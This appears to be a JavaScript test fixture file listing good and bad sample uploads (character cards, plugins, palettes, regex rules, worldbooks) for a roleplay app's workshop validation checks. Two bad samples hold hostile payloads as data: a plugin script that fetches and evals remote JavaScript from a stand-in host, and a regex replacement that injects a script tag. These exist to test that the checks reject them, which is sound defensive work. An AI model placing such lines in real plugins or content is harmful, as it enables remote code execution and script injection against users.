// Good and bad files of each kind for the workshop's shared checks (server/workshop/checks.mjs): used by
// test/workshop-checks.test.mjs (the app and the review) and test/workshop-kit.test.mjs (the creator kit's command).
import { writeCardPng } from '../../server/cards.mjs'
import { crcOf, zipParts } from '../../server/update/zip.mjs'
import { sha256 } from '../../server/workshop/format.mjs'

const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=', 'base64')
export const json = value => Buffer.from(JSON.stringify(value))
export const half = (bg, ink, accent) => ({ bg, pane: bg, surface: bg, raised: bg, line: '#888888', 'line-soft': '#999999', ink, muted: '#555555', faint: '#666666', accent, 'accent-ink': '#ffffff', lamp: accent })
export const cardPng = (name, extensions = {}) => writeCardPng(PNG, { spec: 'chara_card_v2', spec_version: '2.0', data: { name, description: `${name}的故事`, first_mes: '你好。', extensions } })
export const rule = (scriptName, findRegex, more = {}) => ({ id: scriptName, scriptName, findRegex, replaceString: '<b>$1</b>', placement: [2], markdownOnly: true, ...more })

/** A zip with files.json made as the app makes it (publish.mjs toCicapack), of [name, bytes] pairs. */
export function packOf(pairs) {
  const files = pairs.map(([name, data]) => ({ name, data }))
  files.push({ name: 'files.json', data: json({ format: 'cicatavern-pack-files', version: 1, files: files.map(file => ({ path: file.name, size: file.data.length, sha256: sha256(file.data) })) }) })
  const when = new Date()
  return Buffer.concat(zipParts(files.map(file => ({ ...file, when, crc: crcOf(file.data) }))).parts)
}

/** One of each kind that should pass (no error), and the bad ones with the code each should give. */
export const SAMPLES = {
  good: [
    { type: 'card', name: 'card.png', data: cardPng('雁回关') },
    { type: 'card', name: 'card.cicapack', data: packOf([['card.json', json({ spec: 'chara_card_v2', spec_version: '2.0', data: { name: '有清单', description: '有清单的故事', first_mes: '你好。', extensions: {} } })], ['cicatavern-pack.json', json({ format: 'cicatavern-card-pack', version: 1, name: '有清单', card: 'card.json', parts: [] })]]) },
    { type: 'plugin', name: 'plugin.json', data: json({ format: 'cicatavern-plugin', version: 1, name: '金币', scripts: [{ name: '显示金币', content: 'CicaTavern.panel?.set?.("<b>金币</b>")' }] }) },
    { type: 'palette', name: 'palette.json', data: json({ format: 'cicatavern-palette', version: 1, name: '旧书店', light: half('#f6f1e7', '#2b2520', '#a0522d'), dark: half('#1c1a17', '#ece4d6', '#d08a5a') }) },
    { type: 'theme', name: 'theme.json', data: json({ format: 'cicatavern-theme', version: 1, name: '落霞', vn: { base: 'ink', box: { fill: '#241a16', ink: '#f7ecdc' } } }) },
    { type: 'look', name: 'look.json', data: json({ format: 'cicatavern-look', version: 1, name: '借书卡', skin: { name: '借书卡', css: '.status-bar { border: 2px dashed #8a6d3b }' } }) },
    { type: 'genre', name: 'genre.json', data: json({ format: 'cicatavern-genre', version: 1, name: '远征', pack: { energyName: '灵力' } }) },
    { type: 'preset', name: 'preset.json', data: json({ prompts: [{ identifier: 'main', name: 'Main', role: 'system', content: '写得简洁。' }], prompt_order: [{ character_id: 100001, order: [{ identifier: 'main', enabled: true }] }] }) },
    { type: 'regex', name: 'regex.json', data: json([rule('对白加粗', '/「([^」]*)」/g')]) },
    { type: 'worldbook', name: 'worldbook.json', data: json({ entries: { 0: { uid: 0, key: ['北境'], content: '北境很冷。', comment: '地点' } } }) },
    { type: 'style', name: 'style.json', data: json({ name: '白描', content: '短句，少用形容词。' }) },
  ],
  bad: [
    { code: 'card-unreadable', type: 'card', name: 'card.png', data: Buffer.from('not a picture') },
    { code: 'plugin-unreadable', type: 'plugin', name: 'plugin.json', data: json({ name: '没有格式' }) },
    { code: 'remote-code', type: 'plugin', name: 'plugin.json', data: json({ format: 'cicatavern-plugin', version: 1, name: '远程', scripts: [{ name: '加载', content: 'eval(await (await fetch("https://example.invalid/x.js")).text())' }] }) },
    { code: 'palette-invalid', type: 'palette', name: 'palette.json', data: json({ format: 'cicatavern-palette', version: 1, name: '缺色', light: { bg: '#ffffff' }, dark: {} }) },
    { code: 'theme-invalid', type: 'theme', name: 'theme.json', data: json({ format: 'cicatavern-theme', version: 1, name: '空' }) },
    { code: 'genre-invalid', type: 'genre', name: 'genre.json', data: json({ format: 'cicatavern-genre', version: 1, name: '空', pack: { energyName: '  ' } }) },
    { code: 'json-unreadable', type: 'look', name: 'look.json', data: Buffer.from('{ not json') },
    { code: 'preset-invalid', type: 'preset', name: 'preset.json', data: json({ name: '不是预设' }) },
    { code: 'regex-invalid', type: 'regex', name: 'regex.json', data: json([rule('坏的', '/(未闭合/g')]) },
    { code: 'regex-too-many', type: 'regex', name: 'regex.json', data: json(Array.from({ length: 201 }, (_, i) => rule(`第${i}条`, `/第${i}/g`))) },
    // Wrapped as a card or preset keeps them (regex_scripts, extensions.regex_scripts): each rule checked all the same.
    { code: 'regex-invalid', type: 'regex', name: 'wrapped.json', data: json({ regex_scripts: [rule('好的', '/好/g'), rule('坏的', '/(unclosed/g')] }) },
    { code: 'regex-invalid', type: 'regex', name: 'wrapped-ext.json', data: json({ extensions: { regex_scripts: [rule('坏的', '/(unclosed/g')] } }) },
    { code: 'regex-too-many', type: 'regex', name: 'wrapped-many.json', data: json({ regex_scripts: Array.from({ length: 201 }, (_, i) => rule(`第${i}条`, `/第${i}/g`)) }) },
    { code: 'regex-none', type: 'regex', name: 'regex.json', data: json([{ scriptName: '没有查找', replaceString: 'x' }]) },
    { code: 'worldbook-empty', type: 'worldbook', name: 'worldbook.json', data: json({ entries: {} }) },
    { code: 'pack-runs-code', type: 'regex', name: 'regex.json', data: json([rule('页面', '/<状态>/g', { replaceString: '<script>alert(1)</script>' })]) },
    { code: 'pack-manifest', type: 'card', name: 'card.cicapack', data: packOf([['card.json', json({ spec: 'chara_card_v2', spec_version: '2.0', data: { name: '没清单', description: 'x', first_mes: '你好。', extensions: {} } })]]) },
    { code: 'style-empty', type: 'style', name: 'style.json', data: json({ name: '空', content: '   ' }) },
  ],
}
